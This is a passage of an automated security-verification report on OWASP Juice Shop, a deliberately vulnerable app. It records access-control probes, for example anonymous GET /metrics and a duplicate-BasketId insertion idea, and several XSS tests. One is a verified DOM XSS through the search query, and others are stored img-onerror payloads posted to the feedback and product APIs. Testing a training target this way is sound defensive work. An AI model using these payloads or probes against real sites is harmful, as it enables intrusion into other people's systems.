experiment check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
verdict not accepted: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
verdict not accepted: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-122-40d1b9a68a3f80c6-poc.har`, `evidence/T-122-40d1b9a68a3f80c6-metrics-endpoint-exposed-without-authentication-http-1.png` · [test details](#details-t-122)

<a id="t-123"></a>
#### 🟨 T-123 · Metrics endpoint exposed without authentication or role check — server.ts:769

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-22 13:12 UTC | [F-123](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-123) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (sign.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /metrics` | admin-1 | 200, 26395 bytes |
| **3** | `GET /metrics` | account-1 | 200, 26413 bytes |
| **4** | `GET /metrics` | account-2 | 200, 26406 bytes |
| **5** | `GET /metrics` | anonymous | 200, 26414 bytes |
| **6** | `GET /vrf58166318c1263f37` | anonymous | 200, 9984 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-123-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 2** · `GET /metrics` as admin-1 → 200, 26395 bytes

```http
GET /metrics HTTP/1.1
authorization: ⟦[identity admin-1]⟧

HTTP/1.1 200 OK
content-type: text/plain; version=0.0.4; charset=utf-8

[body not kept: compared in code only (VER-057), 26395 bytes]
```

**Step 3** · `GET /metrics` as account-1 → 200, 26413 bytes

```http
GET /metrics HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: text/plain; version=0.0.4; charset=utf-8

[body not kept: compared in code only (VER-057), 26413 bytes]
```

**Step 4** · `GET /metrics` as account-2 → 200, 26406 bytes

```http
GET /metrics HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: text/plain; version=0.0.4; charset=utf-8

[body not kept: compared in code only (VER-057), 26406 bytes]
```

**Step 5** · `GET /metrics` as anonymous → 200, 26414 bytes

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK
content-type: text/plain; version=0.0.4; charset=utf-8

# HELP juiceshop_llm_input_tokens_total Number of total input tokens processed
# TYPE juiceshop_llm_input_tokens_total counter
juiceshop_llm_input_tokens_total{app="juiceshop"} 0

# HELP juiceshop_llm_input_tokens Number of input tokens processed
# TYPE juiceshop_llm_input_tokens counter

# HELP juiceshop_llm_output_tokens_total Number of total output tokens processed
# TYPE juiceshop_llm_output_tokens_total counter
juiceshop_llm_output_tokens_total{app="juiceshop"} 0

# HELP juiceshop_llm_output_tokens Number of output tokens processed
[…]
[…] excerpt; full record in HAR
```

**Step 6** · `GET /vrf58166318c1263f37` as anonymous → 200, 9984 bytes

```http
GET /vrf58166318c1263f37 HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

[body not kept: compared in code only (VER-057), 9984 bytes]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/metrics` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is n….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /metrics
Responses  crafted 200, 26395 B · 200, 26413 B · 200, 26406 B · 200, 26414 B · 200, 9984 B

the agent said: "/metrics exposes operational data without any auth guard; unauthenticated requests should get the same response as an authenticated account."

experiment check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
verdict not accepted: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
verdict not accepted: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-123-poc.har`, `evidence/T-123-metrics-endpoint-exposed-without-authentication-or-role-http-1.png` · [test details](#details-t-123)

<a id="t-114"></a>
#### 🟨 T-114 · Data export selects orders by masked e-mail address — routes/dataExport.ts:33

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2026-12-22 13:16 UTC | [F-114](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-114) |

**Why not confirmed:** Prerequisite not met: the target did not show that account-1 (jim@juice-sh.op) and account-2 (bender@juice-sh.op) masked e-mails (vowels replaced by *) must be identical for the collision vulnerability to be testable between these two existing accounts.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **5** | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-114-93817847f2a7ff05-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Checked whether the two available normal test accounts have e-mails that collide under the vowel-masking used by the data-export handler (routes/dataExport.ts:33). Their e-mail addresses are different and do not mask to the same string, so the cross-account leak described by the finding could not be reproduced with the available identities.
```

**Normal request · step 4** · `GET /rest/user/whoami` as account-1 → 200, 118 bytes

```text
Test agent: account-1 identity check
⟦jim@juice-sh.op⟧: account-1 e-mail
```

```http
GET /rest/user/whoami HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"user":{"id":2,"email":"⟦jim@juice-sh.op⟧","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg"}}
```

**Normal request · step 5** · `GET /rest/user/whoami` as account-2 → 200, 121 bytes

```text
Test agent: account-2 identity check
⟦bender@juice-sh.op⟧: account-2 e-mail
```

```http
GET /rest/user/whoami HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"user":{"id":3,"email":"⟦bender@juice-sh.op⟧","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg"}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Prerequisite not met: the target did not show that account-1 (jim@juice-sh.op) and account-2 (bender@juice-sh.op) masked e-mails (vowels replaced by *) must be identical for the collision vulnerability to be testable between these two exis….

Cross-run key `routes/dataexport.ts|CWE-639` · files: `evidence/T-114-93817847f2a7ff05-poc.har`, `evidence/T-114-93817847f2a7ff05-data-export-selects-orders-by-masked-e-mail-address-http-…` · [test details](#details-t-114)

<a id="t-119"></a>
#### 🟨 T-119 · Product creation lacks a role check — server.ts:399

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟡 Medium, unchanged | CWE-862 · access control | not-reviewed | 2026-12-22 13:17 UTC | [F-119](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-119) |

**Why not confirmed:** Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send.

Cross-run key `server.ts|CWE-862` · [test details](#details-t-119)

<a id="t-121"></a>
#### 🟨 T-121 · Unauthenticated hint update — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟡 Medium, unchanged | CWE-862 · access control | not-reviewed | 2026-12-22 13:18 UTC | [F-121](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-121) |

**Why not confirmed:** Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.
- **Deviation:** the owner created its own test resource with POST /api/Hints, a route the assessment names for this resource outside this finding (VER-043).

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /api/Hints` | account-1 | 401, 994 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Hints/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Hints/:id

the agent said: "PUT /api/Hints/:id lacks an auth guard, allowing an unauthenticated caller to overwrite a hint created by account-1"
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-121-poc.har`, `evidence/T-121-unauthenticated-hint-update-http-1.png` · [test details](#details-t-121)

<a id="t-124"></a>
#### 🟨 T-124 · Basket item add validates first BasketId but stores — routes/basketItems.ts:42

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-863 · access control | clear | 2026-12-22 13:20 UTC | [F-124](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-124) |

**Why not confirmed:** Agent's assessment: Source confirms the access-control flaw pattern at routes/basketItems.ts:42 (checks basketIds[0], stores basketIds[last]).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 4 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **9** | `GET /rest/basket/3` | account-2 | 200, 793 bytes |
| **10** | `POST /api/BasketItems` | account-2 | 400, 61 bytes |
| **11** | `POST /api/BasketItems` | account-2 | 400, 61 bytes |
| **12** | `POST /api/BasketItems` | account-2 | 400, 61 bytes |
| **14** | `POST /api/BasketItems` | account-2 | 400, 61 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-124-1c44e8664d58caf8-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 9** (owner reads its record) · `GET /rest/basket/3` as account-2 → 200, 793 bytes

```http
GET /rest/basket/3 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 3
/data/UserId: 3
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 5
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-22T12:42:11.048Z"
```

**Normal request · step 10** (owner creates the record) · `POST /api/BasketItems` as account-2 → 400, 61 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-2]⟧
content-type: application/json

{"ProductId":4,"BasketId":3,"quantity":"vrf47155b7a202f11f3"}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"We are out of stock! Sorry for the inconvenience."}
```

**Normal request · step 11** (owner creates the record) · `POST /api/BasketItems` as account-2 → 400, 61 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-2]⟧
content-type: application/json

{"ProductId":1,"BasketId":3,"quantity":"vrf47155b7a202f11f3"}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"You can order only up to 5 items of this product."}
```

**Normal request · step 12** (owner creates the record) · `POST /api/BasketItems` as account-2 → 400, 61 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-2]⟧
content-type: application/json

{"ProductId":2,"BasketId":3,"quantity":"vrf47155b7a202f11f3"}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"We are out of stock! Sorry for the inconvenience."}
```

**Normal request · step 14** (owner creates the record) · `POST /api/BasketItems` as account-2 → 400, 61 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-2]⟧
content-type: application/json

{"ProductId":3,"BasketId":3,"quantity":"vrf47155b7a202f11f3"}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"We are out of stock! Sorry for the inconvenience."}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 7 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms the access-control flaw pattern at routes/basketItems.ts:42 (checks basketIds[0], stores basketIds[last]).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems

the agent said: "A duplicate BasketId key in POST /api/BasketItems passes the ownership check on the first value but stores the last value, letting account-1 insert an item into account-2's basket despite the check."
```

</details>

Cross-run key `routes/basketitems.ts|CWE-863` · files: `evidence/T-124-1c44e8664d58caf8-poc.har`, `evidence/T-124-1c44e8664d58caf8-basket-item-add-validates-first-basketid-but-stores-http-…` · [test details](#details-t-124)

<a id="t-101"></a>
#### 🟨 T-101 · Unauthenticated log directory listing and file serving — server.ts:304

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-548 · access control | clear | 2026-12-22 13:22 UTC | [F-101](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-101) |

**Why not confirmed:** Agent's assessment: Source at server.ts:304 shows /support/logs registered with serveIndexMiddleware/serveIndex before any auth middleware, consistent with the described unauthenticated directory listing.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source at server.ts:304 shows /support/logs registered with serveIndexMiddleware/serveIndex before any auth middleware, consistent with the described unauthenticated directory listing.

Cross-run key `server.ts|CWE-548` · [test details](#details-t-101)

### Cross-Site Scripting (XSS)

<a id="t-032"></a>
#### 🟥 T-032 · DOM XSS from search query rendered as trusted — search-result.component.ts:146

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | 🟠 High, unchanged | CWE-79 · XSS | not-reviewed | 2026-12-22 13:32 UTC | [F-032](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-032) |

**What the test showed:** Cross-site scripting, because a script sent in the request ran in the browser.

- ✓ **Why this proves it:** The browser showed a dialog with the Verifier's random marker. Only a script that ran can produce it; a payload that is merely reflected in the answer does not count.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **1** | `browser GET /#/search?q=<img src=x onerror=alert('vrfeffe413b'.concat('1e659edb'))>` | anonymous | 200, 9984 bytes, marker executed, 44 requests |

##### Exploit in the application

![Application screenshot evidence/T-032-dom-xss-from-search-query-rendered-as-trusted.png](evidence/T-032-dom-xss-from-search-query-rendered-as-trusted.png)

```text
Application browser capture; highlights and captions added by the Verifier. Illustrates recorded step 1. View as anonymous. Dialog drawn from the recorded execution event.
```

```text
Test agent's explanation: Screenshot shows alert dialog with marker executed on search page after navigating with malicious q parameter.
```


##### Evidence images

![Evidence image evidence/T-032-dom-xss-from-search-query-rendered-as-trusted-http-2.png](evidence/T-032-dom-xss-from-search-query-rendered-as-trusted-http-2.png)

![Evidence image evidence/T-032-dom-xss-from-search-query-rendered-as-trusted-explanation-1.png](evidence/T-032-dom-xss-from-search-query-rendered-as-trusted-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-032-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Attacker goal: run arbitrary JS in a victim's browser via a crafted search link. The payload lives only in the URL fragment (#/search?q=...), which browsers never send to the server, so the HTTP record shows only the normal app-shell page load; the real proof is the browser firing an alert with the test marker during that load.
```

**Outcome · step 1** · `GET /#/search?q=<img src=x onerror=alert('vrfeffe413b'.concat('1e659edb'))>` as anonymous → 200, 9984 bytes, marker executed, 44 requests

```text
Test agent: Browser loads app shell, then client router renders q payload via innerHTML and executes it
Verifier's observation: marker executed
```

```http
GET / HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

<!doctype html>
<html lang="en" data-beasties-container>
<head>
  <meta charset="utf-8">
  <title>OWASP Juice Shop</title>
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — The injected script ran in the browser.
- **Verdict** — 🔴 **Verified.**

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · files: `evidence/T-032-dom-xss-from-search-query-rendered-as-trusted.json`, `evidence/T-032-dom-xss-from-search-query-rendered-as-trusted.png`, `evidence/T-032-poc.har`, `evidence/T-032-dom-xss-from-search-query-rendered-as-trusted-http-2.png`, `evidence/T-032-dom-xss-from-search-query-rendered-as-trusted-explanation-1.png` · [test details](#details-t-032)

<a id="t-029"></a>
#### 🟨 T-029 · Stored XSS from feedback comments rendered as trusted — about.component.ts:120

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | clear | 2026-12-22 13:25 UTC | [F-029](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-029) |

**Why not confirmed:** No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /rest/captcha` | anonymous | 200, 47 bytes |
| **7** | `POST /api/Feedbacks` | anonymous | 201, 152 bytes |
| **8** | `browser GET /#/about` | anonymous | 200, 9984 bytes, marker not executed, 30 requests |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-029-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 8** (without the XSS payload) · `GET /#/about` as anonymous → 200, 9984 bytes, marker not executed, 30 requests

```text
opened in the browser: /#/about
XSS payload ran in the browser: no
```

The page's first request below; the part after # stays in the browser.

```http
GET / HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

[page source omitted: the browser observation above decides the XSS test; full record in HAR]
```

**Attack · step 7** (carries the XSS payload) · `POST /api/Feedbacks` as anonymous → 201, 152 bytes

```text
Compared with the normal request in step 8: status 201 instead of 200; the answer differs (9984 → 152 characters).
```

```http
POST /api/Feedbacks HTTP/1.1
content-type: application/json

{"comment":"<img src=x onerror=\"alert('⟦vrfcb925708⟧'.concat('cb9b82f4'))\">","rating":5,"captchaId":0,"captcha":"80"}

HTTP/1.1 201 Created
location: /api/Feedbacks/9
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":9,"comment":"","rating":5,"updatedAt":"2026-12-22T13:24:08.944Z","createdAt":"2026-12-22T13:24:08.944Z","UserId":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
verdict not accepted: the browser did not complete an unblocked execution attempt
```

</details>

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79` · files: `evidence/T-029-poc.har`, `evidence/T-029-stored-xss-from-feedback-comments-rendered-as-trusted-http-1.png` · [test details](#details-t-029)

<a id="t-030"></a>
#### 🟨 T-030 · Stored XSS from user emails in admin table — administration.component.ts:74

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | clear | 2026-12-22 13:27 UTC | [F-030](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-030) |

**Why not confirmed:** No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /api/Users` | anonymous | 201, 374 bytes |
| 4 | `browser GET /#/administration` | admin-1 | 200, 9984 bytes, marker not executed, 26 requests |
| 5 | `browser GET /#/administration` | admin-1 | 200, 9984 bytes, marker not executed, 26 requests |
| 7 | `browser GET /#/administration` | admin-1 | 200, 9984 bytes, marker not executed, 26 requests |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: the browser did not complete an unblocked execution attempt
```

</details>

Cross-run key `frontend/src/app/administration/administration.component.ts|CWE-79` · files: `evidence/T-030-poc.har`, `evidence/T-030-stored-xss-from-user-emails-in-admin-table-http-1.png` · [test details](#details-t-030)

<a id="t-031"></a>
#### 🟨 T-031 · Product and challenge descriptions rendered — search-result.component.ts:113

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | clear | 2026-12-22 13:31 UTC | [F-031](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-031) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **6** | `POST /api/Products` | account-1 | 201, 295 bytes |
| 7 | `browser GET /#/search?q=vrfebc61b21` | anonymous | 200, 9984 bytes, marker not executed, 43 requests |
| 8 | `browser GET /#/search?q=vrfebc61b21` | anonymous | 200, 9984 bytes, marker not executed, 43 requests |
| 10 | `browser GET /#/hacking-instructor` | anonymous | 200, 9984 bytes, marker not executed, 50 requests |
| 11 | `browser GET /#/search?q=vrfebc61b21962c1829` | anonymous | 200, 9984 bytes, marker not executed, 43 requests |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-031-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Attack · step 6** (carries the XSS payload) · `POST /api/Products` as account-1 → 201, 295 bytes

```http
POST /api/Products HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"name":"⟦vrfebc61b21⟧","description":"<img src=x onerror=\"alert('⟦vrfebc61b21⟧'.concat('962c1829'))\">","price":1,"deluxePrice":1}

HTTP/1.1 201 Created
location: /api/Products/58
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"⟦vrfebc61b21⟧","description":"<img src=x onerror=\"alert('⟦vrfebc61b21⟧'.concat('962c1829'))\">","price":1,"deluxePrice":1,"updatedAt":"2026-12-22T13:28:52.213Z","createdAt":"2026-12-22T13:28:52.213Z","image":null,"alternateImages":null,"deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · files: `evidence/T-031-poc.har`, `evidence/T-031-product-and-challenge-descriptions-rendered-http-1.png` · [test details](#details-t-031)

<a id="t-004"></a>
#### 🟨 T-004 · Angular Sanitizer Bypass XSS

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | needs-attention | 2026-12-22 13:34 UTC | [F-004](../../../../../../results/juice-shop/standard/20261222-105035_dev_2b501f2c/appsec-assessment-juice-shop-standard.html#t-004) |

**Why not confirmed:** No proof: the agent's negative verdict failed the proof check: the browser did not complete an unblocked execution attempt.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /api/Feedbacks/` | account-1 | 500, 2310 bytes |
| 4 | `GET /rest/captcha` | account-1 | 200, 46 bytes |
| **5** | `POST /api/Feedbacks/` | account-1 | 201, 153 bytes |
| **6** | `GET /api/Feedbacks/10` | account-1 | 200, 153 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-004-df6ba5dbd0f32a1f-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 6** (without the XSS payload) · `GET /api/Feedbacks/10` as account-1 → 200, 153 bytes

```http
GET /api/Feedbacks/10 HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"UserId":null,"id":10,"comment":"","rating":5,"createdAt":"2026-12-22T13:33:22.713Z","updatedAt":"2026-12-22T13:33:22.713Z"}}
```

**Attack · step 5** (carries the XSS payload) · `POST /api/Feedbacks/` as account-1 → 201, 153 bytes

```text
Compared with the normal request in step 6: status 201 instead of 200, the same JSON content.
```

```http
POST /api/Feedbacks/ HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"comment":"<img src=x onerror=\"alert('⟦vrfe38607a6⟧'.concat('c66073a5'))\">","rating":5,"captchaId":1,"captcha":"1"}

HTTP/1.1 201 Created
location: /api/Feedbacks/10
content-type: application/json; charset=utf-8

